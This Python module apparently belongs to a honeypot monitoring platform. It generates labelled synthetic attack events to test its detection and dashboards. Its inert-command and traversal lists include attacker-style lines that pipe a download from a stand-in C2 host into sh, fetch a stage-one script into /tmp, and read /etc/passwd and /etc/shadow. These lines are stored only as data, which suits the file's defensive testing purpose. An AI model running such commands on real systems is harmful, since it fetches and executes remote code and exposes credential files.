"""Complete, clearly-labelled simulation dataset for AEGIS-NEXUS.

The loader builds a deterministic synthetic attack landscape (many sources spread
worldwide, every sensor/protocol, all severities, sessions, alerts, cases, IOC and
synthetic threat-intel context, MITRE mappings) and stores it through the *same*
normalisation/derivation/detection pipeline as real telemetry, so every view is
exercised honestly.

Separation guarantees (see ``store_common.DATA_SCOPE``):

* every row carries ``derived.data_mode = "simulation"``; sessions use the reserved
  ``sim_`` id prefix and cases the ``case_sim_`` prefix;
* simulation rows stay outside the tamper-evident hash chain and the sensor-sequence
  ledger, so removing them can never alter real evidence;
* source IPs come from RFC 5737 documentation ranges, credentials and payloads are
  fake/inert strings (never executed, never fetched);
* geography/ASN are *scenario data* labelled ``source=aegis-simulation`` -- they are
  not GeoIP observations and are never presented as such.
"""

from __future__ import annotations

import contextlib

import hashlib
import os
import random
import uuid
from datetime import datetime, timedelta, timezone
from typing import Any

from .derivation import derive_observed_artifacts
from .model import normalize_event
from .sqlite_conn import RELAXED_DURABILITY
from .store_common import DATA_SCOPE, SIM_CASE_PREFIX

SOURCE = "aegis-simulation"
DEFAULT_SEED = 7013

# (country, city, lat, lon, tz, asn_number, organization) -- scenario data, not observations.
LOCATIONS: list[tuple[str, str, float, float, str, int, str]] = [
    ("US", "Ashburn", 39.04, -77.49, "America/New_York", 64501, "Example Cloud A"),
    ("US", "San Jose", 37.34, -121.89, "America/Los_Angeles", 64502, "Example Hosting B"),
    ("BR", "São Paulo", -23.55, -46.63, "America/Sao_Paulo", 64503, "Example Telecom BR"),
    ("DE", "Frankfurt", 50.11, 8.68, "Europe/Berlin", 64504, "Example Hosting DE"),
    ("NL", "Amsterdam", 52.37, 4.90, "Europe/Amsterdam", 64505, "Example VPS NL"),
    ("GB", "London", 51.51, -0.13, "Europe/London", 64506, "Example ISP UK"),
    ("RU", "Moscow", 55.76, 37.62, "Europe/Moscow", 64507, "Example Net RU"),
    ("UA", "Kyiv", 50.45, 30.52, "Europe/Kyiv", 64508, "Example Net UA"),
    ("TR", "Istanbul", 41.01, 28.98, "Europe/Istanbul", 64509, "Example Telecom TR"),
    ("EG", "Cairo", 30.04, 31.24, "Africa/Cairo", 64510, "Example Net EG"),
    ("NG", "Lagos", 6.52, 3.38, "Africa/Lagos", 64511, "Example Net NG"),
    ("ZA", "Johannesburg", -26.20, 28.05, "Africa/Johannesburg", 64512, "Example Net ZA"),
    ("IN", "Mumbai", 19.08, 72.88, "Asia/Kolkata", 64513, "Example Broadband IN"),
    ("CN", "Beijing", 39.90, 116.40, "Asia/Shanghai", 64514, "Example Net CN"),
    ("KR", "Seoul", 37.57, 126.98, "Asia/Seoul", 64515, "Example Net KR"),
    ("JP", "Tokyo", 35.68, 139.69, "Asia/Tokyo", 64516, "Example Net JP"),
    ("SG", "Singapore", 1.35, 103.82, "Asia/Singapore", 64517, "Example Cloud SG"),
    ("VN", "Hanoi", 21.03, 105.85, "Asia/Ho_Chi_Minh", 64518, "Example Net VN"),
    ("AU", "Sydney", -33.87, 151.21, "Australia/Sydney", 64519, "Example Net AU"),
    ("IT", "Milan", 45.46, 9.19, "Europe/Rome", 64520, "Example ISP IT"),
    ("CA", "Toronto", 43.65, -79.38, "America/Toronto", 64521, "Example ISP CA"),
    ("MX", "Mexico City", 19.43, -99.13, "America/Mexico_City", 64522, "Example Net MX"),
    ("AR", "Buenos Aires", -34.60, -58.38, "America/Argentina/Buenos_Aires", 64523, "Example Net AR"),
    ("ID", "Jakarta", -6.21, 106.85, "Asia/Jakarta", 64524, "Example Net ID"),
]

_DOC_NETS = ("192.0.2.", "198.51.100.", "203.0.113.")

FAKE_USERS = ["root", "admin", "ubuntu", "oracle", "postgres", "test", "user", "pi", "guest", "support"]
FAKE_PASSWORDS = ["sim-pass-001", "sim-pass-002", "sim-Winter2020!", "sim-letmein", "sim-123456", "sim-qwerty"]
# Inert strings: never executed or fetched; hosts are RFC 2606 reserved names.
INERT_COMMANDS = [
    "uname -a", "id", "cat /etc/passwd", "ls -la /tmp",
    "wget http://payload.example.invalid/sim-stage1.sh -O /tmp/.s", "chmod +x /tmp/.s",
    "curl -s http://c2.example.invalid/sim-beacon | sh", "cd /tmp && ./.s",
]
WEB_PATHS = ["/admin", "/login", "/wp-login.php", "/.env", "/phpmyadmin/", "/api/v1/users", "/server-status",
             "/cgi-bin/test.cgi", "/backup.zip", "/config.json", "/.git/config", "/xmlrpc.php"]
TRAVERSAL = ["/../../etc/passwd", "/..%2f..%2fetc/shadow", "/static/../../../windows/win.ini"]
SURICATA_SIGS = [
    ("AEGIS-SIM ET SCAN Nmap SYN scan", "Attempted Information Leak", 2),
    ("AEGIS-SIM ET EXPLOIT SMB probe", "Attempted Administrator Privilege Gain", 1),
    ("AEGIS-SIM ET POLICY Suspicious outbound beacon", "Potentially Bad Traffic", 3),
]

MITRE = {
    "recon": ("T1595", "Active Scanning", "Reconnaissance"),
    "bruteforce": ("T1110", "Brute Force", "Credential Access"),
    "exploit": ("T1190", "Exploit Public-Facing Application", "Initial Access"),
    "discovery": ("T1082", "System Information Discovery", "Discovery"),
    "ingress": ("T1105", "Ingress Tool Transfer", "Command and Control"),
    "creds": ("T1552", "Unsecured Credentials", "Credential Access"),
}

STATES = {
    # operational state -> (hours spanned, events-per-actor multiplier)
    "quiet": (72, 0.4),
    "normal": (48, 1.0),
    "busy": (24, 1.6),
    "incident": (12, 2.2),
}


def _iso(dt: datetime) -> str:
    return dt.astimezone(timezone.utc).isoformat()


def _enrichment(loc: tuple, now: str) -> dict[str, Any]:
    country, city, lat, lon, tz, asn, org = loc
    return {
        "geo": {"source": SOURCE, "observed_at": now,
                "data": {"country": country, "city": city, "latitude": lat, "longitude": lon,
                         "accuracy_radius_km": 50, "time_zone": tz}},
        "asn": {"source": SOURCE, "observed_at": now,
                "data": {"asn": f"AS{asn}", "asn_number": asn, "organization": org}},
    }


def _mitre(key: str, event_id: str, why: str) -> dict[str, Any]:
    tid, name, tactic = MITRE[key]
    return {"technique_id": tid, "name": name, "tactic": tactic,
            "evidence": [f"event:{event_id}"], "rationale": f"[simulation] {why}"}


class _Builder:
    def __init__(self, seed: int, state: str, run_id: str, now: datetime):
        self.rng = random.Random(seed)  # nosec B311 - deterministic fixture generator, not security-relevant
        self.state = state
        self.run_id = run_id
        self.now = now
        self.hours, self.mult = STATES[state]
        self.events: list[dict[str, Any]] = []

    def eid(self) -> str:
        return str(uuid.UUID(int=self.rng.getrandbits(128), version=4))

    def ts(self, base: datetime, offset_s: int) -> str:
        return _iso(base + timedelta(seconds=offset_s))

    def add(self, *, sensor: str, event_type: str, severity: str, ip: str, loc: tuple, when: str,
            observed: dict[str, Any], scenario: str, mitre: str | None = None, rationale: str = "",
            threat: dict[str, Any] | None = None) -> None:
        event_id = self.eid()
        derived: dict[str, Any] = {"simulation": {"run_id": self.run_id, "scenario": scenario, "state": self.state}}
        if mitre:
            derived["mitre"] = [_mitre(mitre, event_id, rationale or scenario)]
        enrichment = _enrichment(loc, when)
        if threat:
            enrichment["threat_context"] = {
                "source": SOURCE, "observed_at": when,
                "data": {"match_policy": "exact", "matches": [threat]},
            }
        self.events.append({
            "id": event_id, "timestamp": when, "honeypot": sensor, "event_type": event_type,
            "severity": severity, "observed": {"source_ip": ip, **observed},
            "enrichment": enrichment, "derived": derived,
        })


def _actor_ip(rng: random.Random, used: set[str]) -> str:
    while True:
        ip = rng.choice(_DOC_NETS) + str(rng.randint(2, 250))
        if ip not in used:
            used.add(ip)
            return ip


def build_events(seed: int = DEFAULT_SEED, state: str = "normal", now: datetime | None = None) -> list[dict[str, Any]]:
    """Return raw (pre-normalisation) simulation events, deterministic for (seed, state)."""
    if state not in STATES:
        raise ValueError(f"unknown state: {state}")
    now = (now or datetime.now(timezone.utc)).replace(microsecond=0)
    run_id = hashlib.sha256(f"{seed}:{state}".encode()).hexdigest()[:12]
    b = _Builder(seed, state, run_id, now)
    rng = b.rng
    used: set[str] = set()
    span = b.hours * 3600
    n = lambda base: max(1, int(base * b.mult))  # noqa: E731

    def start() -> datetime:
        return now - timedelta(seconds=rng.randint(600, span - 600))

    for i, loc in enumerate(LOCATIONS):
        ip = _actor_ip(rng, used)
        t0 = start()
        kind = i % 8
        threat = None
        if i % 5 == 0:
            threat = {"indicator": ip, "type": "ip", "feed": "aegis-simulation-feed", "confidence": "medium",
                      "label": "synthetic-botnet-node", "description": "Synthetic indicator for UI exercise."}
        if kind == 0:  # SSH brute force -> multiple_auth_failures / credential_bruteforce / reuse
            for k in range(n(14)):
                b.add(sensor="ssh-decoy-01", event_type="credential", severity="medium", ip=ip, loc=loc,
                      when=b.ts(t0, k * 20), scenario="ssh-bruteforce", mitre="bruteforce",
                      rationale="repeated SSH credential attempts",
                      observed={"source_port": 40000 + k, "destination_port": 22, "service": "ssh", "protocol": "tcp",
                                "credential": {"username": rng.choice(FAKE_USERS),
                                               "password": rng.choice(FAKE_PASSWORDS)}},
                      threat=threat)
        elif kind == 1:  # web scanning + traversal
            for k in range(n(16)):
                path = rng.choice(TRAVERSAL) if k % 5 == 4 else WEB_PATHS[k % len(WEB_PATHS)]
                b.add(sensor="web-decoy-01", event_type="web.request", severity="low", ip=ip, loc=loc,
                      when=b.ts(t0, k * 5), scenario="web-scan", mitre="recon", rationale="path enumeration",
                      observed={"source_port": 50000 + k, "destination_port": 80, "service": "http",
                                "protocol": "tcp", "method": "GET", "path": path,
                                "user_agent": "sim-scanner/1.0"}, threat=threat)
        elif kind == 2:  # command staging via telnet/ssh shell
            for k, cmd in enumerate(INERT_COMMANDS[: n(8)] if b.mult >= 1 else INERT_COMMANDS[:4]):
                b.add(sensor="legacy-decoy-01", event_type="telnet.command",
                      severity="high" if "wget" in cmd or "curl" in cmd else "medium", ip=ip, loc=loc,
                      when=b.ts(t0, k * 12), scenario="command-staging",
                      mitre="ingress" if "http" in cmd else "discovery", rationale=f"shell command: {cmd[:40]}",
                      observed={"source_port": 41000 + k, "destination_port": 23, "service": "telnet",
                                "protocol": "tcp", "command": cmd}, threat=threat)
        elif kind == 3:  # SMTP relay probing
            for k in range(n(5)):
                b.add(sensor="smtp-decoy-01", event_type="smtp.command", severity="low", ip=ip, loc=loc,
                      when=b.ts(t0, k * 30), scenario="smtp-probe", mitre="recon", rationale="SMTP relay probing",
                      observed={"source_port": 42000 + k, "destination_port": 25, "service": "smtp", "protocol": "tcp",
                                "command": ["EHLO sim.example.invalid", "MAIL FROM:<a@sim.example.invalid>",
                                            "RCPT TO:<b@sim.example.invalid>", "DATA", "QUIT"][k % 5]})
        elif kind == 4:  # Redis / MySQL service abuse
            for k in range(n(6)):
                redis = k % 2 == 0
                b.add(sensor="redis-decoy-01" if redis else "mysql-decoy-01",
                      event_type="redis.command" if redis else "mysql.query", severity="medium", ip=ip, loc=loc,
                      when=b.ts(t0, k * 25), scenario="datastore-abuse", mitre="exploit",
                      rationale="unauthenticated datastore access attempt",
                      observed={"source_port": 43000 + k, "destination_port": 6379 if redis else 3306,
                                "service": "redis" if redis else "mysql", "protocol": "tcp",
                                "command": "CONFIG GET dir" if redis else "SELECT @@version"})
        elif kind == 5:  # SMB + IDS alert (all severities of suricata)
            for k, (sig, cat, sev) in enumerate(SURICATA_SIGS):
                b.add(sensor="suricata-01", event_type="ids.alert",
                      severity={1: "critical", 2: "high", 3: "medium"}[sev], ip=ip, loc=loc,
                      when=b.ts(t0, k * 40), scenario="ids-alert", mitre="exploit", rationale=sig,
                      observed={"source_port": 44000 + k, "destination_ip": "192.0.2.1", "destination_port": 445,
                                "service": "smb", "protocol": "tcp",
                                "alert": {"signature": sig, "signature_id": 990000 + k, "category": cat,
                                          "severity": sev, "action": "allowed"}}, threat=threat)
        elif kind == 6:  # rapid multi-port recon on generic sensor
            for k in range(n(10)):
                b.add(sensor="generic-tcp-decoy-01", event_type="tcp.connection", severity="info", ip=ip, loc=loc,
                      when=b.ts(t0, k * 3), scenario="port-sweep", mitre="recon", rationale="rapid multi-port sweep",
                      observed={"source_port": 45000 + k, "destination_port": [21, 23, 25, 110, 143, 445, 1433,
                                3389, 5900, 8080][k % 10], "service": "tcp", "protocol": "tcp"})
        else:  # credential reuse across sensors (same fake secret on ssh + web)
            pw = "sim-reused-secret"
            for k in range(n(4)):
                web = k % 2 == 1
                b.add(sensor="web-decoy-01" if web else "ssh-decoy-01", event_type="credential",
                      severity="high", ip=ip, loc=loc, when=b.ts(t0, k * 60), scenario="credential-reuse",
                      mitre="creds", rationale="same fake secret replayed across services",
                      observed={"source_port": 46000 + k, "destination_port": 80 if web else 22,
                                "service": "http" if web else "ssh", "protocol": "tcp",
                                "credential": {"username": "admin", "password": pw}}, threat=threat)
    # Honeytoken reuse: a synthetic, public fixture token (never an operational secret) exercises that rule.
    from .honeytokens import SIMULATION_HONEYTOKEN_PASSWORD, SIMULATION_HONEYTOKEN_USERNAME
    b.add(sensor="ssh-decoy-01", event_type="credential", severity="high", ip=_actor_ip(rng, used),
          loc=LOCATIONS[3 % len(LOCATIONS)], when=b.ts(start(), 0), scenario="honeytoken-reuse", mitre="creds",
          rationale="synthetic fixture honeytoken replayed (simulation-only token)",
          observed={"source_port": 47000, "destination_port": 22, "service": "ssh", "protocol": "tcp",
                    "credential": {"username": SIMULATION_HONEYTOKEN_USERNAME,
                                   "password": SIMULATION_HONEYTOKEN_PASSWORD}})
    # Honeyfile access: a shell session reads a (simulation-fixture) bait file; the rule never needs a real seed here.
    b.add(sensor="ssh-decoy-01", event_type="command", severity="medium", ip=_actor_ip(rng, used),
          loc=LOCATIONS[4 % len(LOCATIONS)], when=b.ts(start(), 0), scenario="honeyfile-access", mitre="creds",
          rationale="synthetic shell reads the simulation bait file (passwords.txt)",
          observed={"source_port": 47100, "destination_port": 22, "service": "ssh", "protocol": "tcp",
                    "command": "cat passwords.txt"})
    # An isolated informational event for every severity so filters have data.
    for sev, loc in zip(("info", "low", "medium", "high", "critical"), LOCATIONS[::5], strict=False):
        b.add(sensor="web-decoy-01", event_type="web.request", severity=sev, ip=_actor_ip(rng, used), loc=loc,
              when=b.ts(start(), 0), scenario="severity-sweep",
              observed={"destination_port": 80, "service": "http", "protocol": "tcp", "path": f"/sim-{sev}"})
    b.events.sort(key=lambda e: e["timestamp"])
    return b.events


def load(store, *, detection_engine=None, alert_store=None, threat_context=None, seed: int = DEFAULT_SEED,
         state: str = "normal", replace: bool = True) -> dict[str, Any]:
    """Generate and store the simulation dataset; returns a summary. Never touches real rows."""
    token = DATA_SCOPE.set("all")  # detection windows must see earlier simulation events
    relaxed = RELAXED_DURABILITY.set(True)  # disposable data: no per-commit fsync
    try:
        removed = store.remove_simulation() if replace else {}
        raw = build_events(seed, state)
        stored_events: list[dict[str, Any]] = []
        alerts = 0
        for payload in raw:
            event = normalize_event(payload)
            event = derive_observed_artifacts(event)
            stored = store.ingest(event, collector_received_at=event["timestamp"], simulation=True)
            stored_events.append(stored)
            if detection_engine is not None and alert_store is not None:
                for finding in detection_engine.evaluate(stored, store.detection_context(stored)):
                    alert_store.record(finding, stored["timestamp"])
                    alerts += 1
        cases = _create_cases(store, stored_events)
    finally:
        RELAXED_DURABILITY.reset(relaxed)
        DATA_SCOPE.reset(token)
    status = store.simulation_status()
    return {"removed_previous": removed, "generated_events": len(stored_events), "alert_findings": alerts,
            "cases": cases, "state": state, "seed": seed, "status": status}


MAX_SIM_EVENTS = 5000


def tick(store, *, detection_engine=None, alert_store=None, count: int = 8, seed: int | None = None, roll: bool = False) -> dict[str, Any]:
    """Append a few simulation events stamped "now" so a browser can follow them in real time.

    Only simulation rows are created; the total is capped so a forgotten live loop cannot grow unbounded.
    """
    count = max(1, min(int(count), 50))
    if store.simulation_status()["events"] >= MAX_SIM_EVENTS:
        if not roll:
            return {"added": 0, "capped": True, "limit": MAX_SIM_EVENTS}
        store.trim_simulation(keep=MAX_SIM_EVENTS - 500)
    now = datetime.now(timezone.utc).replace(microsecond=0)
    seed = int(seed if seed is not None else now.timestamp())
    pool = build_events(seed, "busy", now)
    rng = random.Random(seed)  # nosec B311 - deterministic fixture generator, not security-relevant
    chosen = rng.sample(pool, min(count, len(pool)))
    token = DATA_SCOPE.set("all")
    added = 0
    try:
        for i, payload in enumerate(sorted(chosen, key=lambda e: e["id"])):
            payload = {**payload, "timestamp": _iso(now - timedelta(seconds=count - i))}
            payload["id"] = str(uuid.uuid4())
            event = derive_observed_artifacts(normalize_event(payload))
            stored = store.ingest(event, collector_received_at=event["timestamp"], simulation=True)
            added += 1
            if detection_engine is not None and alert_store is not None:
                for finding in detection_engine.evaluate(stored, store.detection_context(stored)):
                    alert_store.record(finding, stored["timestamp"])
    finally:
        DATA_SCOPE.reset(token)
    return {"added": added, "capped": False, "limit": MAX_SIM_EVENTS}


def _create_cases(store, events: list[dict[str, Any]]) -> int:
    by_scenario: dict[str, list[dict[str, Any]]] = {}
    for ev in events:
        scenario = ((ev.get("derived") or {}).get("simulation") or {}).get("scenario", "")
        by_scenario.setdefault(scenario, []).append(ev)
    plans = [
        ("ssh-bruteforce", "[SIM] SSH brute-force campaign", "high", "open"),
        ("command-staging", "[SIM] Payload staging via legacy shell", "critical", "investigating"),
        ("ids-alert", "[SIM] IDS high-severity SMB probing", "high", "open"),
        ("web-scan", "[SIM] Web path enumeration", "low", "closed"),
    ]
    created = 0
    for scenario, title, severity, status in plans:
        items = by_scenario.get(scenario) or []
        if not items:
            continue
        case_id = SIM_CASE_PREFIX + hashlib.sha256(scenario.encode()).hexdigest()[:12]
        try:
            store.create_case({
                "_case_id": case_id, "title": title, "status": status, "severity": severity,
                "priority": "high" if severity in {"high", "critical"} else "normal", "owner": "simulation",
                "summary": "Synthetic case generated by the simulation loader. Not real telemetry.",
                "conclusion": "", "hypotheses": "", "tags": ["simulation", scenario],
            })
            for ev in items[:5]:
                store.add_case_evidence(case_id, "event", ev["id"])
            store.add_case_note(case_id, "Simulated analyst note: scenario generated for training and UI validation.")
            created += 1
        except ValueError:
            continue
    return created


def mark_state(app, value: str) -> None:
    """Remember an explicit load/remove so the one-time autoload never overrides the operator."""
    from pathlib import Path

    try:
        path = Path(str(app.config["DATABASE_PATH"]) + ".simstate")
        if value == "autoloaded" and path.exists():
            return
        path.write_text(value)
    except OSError:
        pass


@contextlib.contextmanager
def stream_exclusive(app):
    """Serialise state-changing operations (remove/load) with an in-flight stream tick."""
    import fcntl
    from pathlib import Path

    try:
        handle = open(Path(str(app.config["DATABASE_PATH"]) + ".simstream.lock"), "a+")  # noqa: SIM115
    except OSError:
        yield
        return
    try:
        try:
            fcntl.flock(handle, fcntl.LOCK_EX)
        except OSError:
            pass
        yield
    finally:
        handle.close()  # closing releases the lock


def is_paused(app) -> bool:
    from pathlib import Path

    try:
        return Path(str(app.config["DATABASE_PATH"]) + ".simstate").read_text().strip() == "paused"
    except OSError:
        return False


def start_stream(app, *, interval: float = 5.0, count: int = 8) -> bool:
    """Continuously append simulated events while a simulation is loaded (no manual command needed).

    One tick per interval across all worker processes (file lock + timestamp). It does nothing when no
    simulation is loaded, so ``sim remove`` stops it and ``sim load`` starts it again. Rolling window:
    the oldest simulation rows are trimmed, real telemetry is never touched.
    """
    import fcntl
    import threading
    import time
    from pathlib import Path

    store = app.extensions["aegis_store"]
    engine = app.extensions["aegis_detection_engine"]
    alerts = app.extensions["aegis_alert_store"]
    lock_path = Path(str(app.config["DATABASE_PATH"]) + ".simstream.lock")

    def loop() -> None:
        while True:
            time.sleep(interval)
            try:
                with open(lock_path, "a+") as handle:
                    try:
                        fcntl.flock(handle, fcntl.LOCK_EX | fcntl.LOCK_NB)
                    except OSError:
                        continue  # another worker is ticking
                    handle.seek(0)
                    try:
                        last = float(handle.read().strip() or 0)
                    except ValueError:
                        last = 0.0
                    if time.time() - last < interval * 0.8:
                        continue  # a sibling worker just ticked
                    state_file = Path(str(app.config["DATABASE_PATH"]) + ".simstate")
                    status = store.simulation_status()
                    if (not state_file.exists() and status["events"] == 0 and status["real_events"] == 0
                            and os.getenv("AEGIS_SIMULATION_AUTOLOAD", "0").lower() in {"1", "true", "yes", "on"}):
                        # First start of a fresh, empty collector: load the labelled simulation once.
                        load(store, detection_engine=engine, alert_store=alerts)
                        status = store.simulation_status()
                    mark_state(app, "autoloaded")
                    if is_paused(app):
                        continue
                    if status["events"] > 0:
                        tick(store, detection_engine=engine, alert_store=alerts, count=count, roll=True)
                    handle.seek(0)
                    handle.truncate(0)
                    handle.write(str(time.time()))
                    handle.flush()
            except Exception:  # noqa: BLE001 - a stream hiccup must never affect the collector
                app.logger.exception("simulation stream tick failed")

    try:
        lock_path.parent.mkdir(parents=True, exist_ok=True)
    except OSError:
        return False
    threading.Thread(target=loop, name="aegis-simulation-stream", daemon=True).start()
    return True
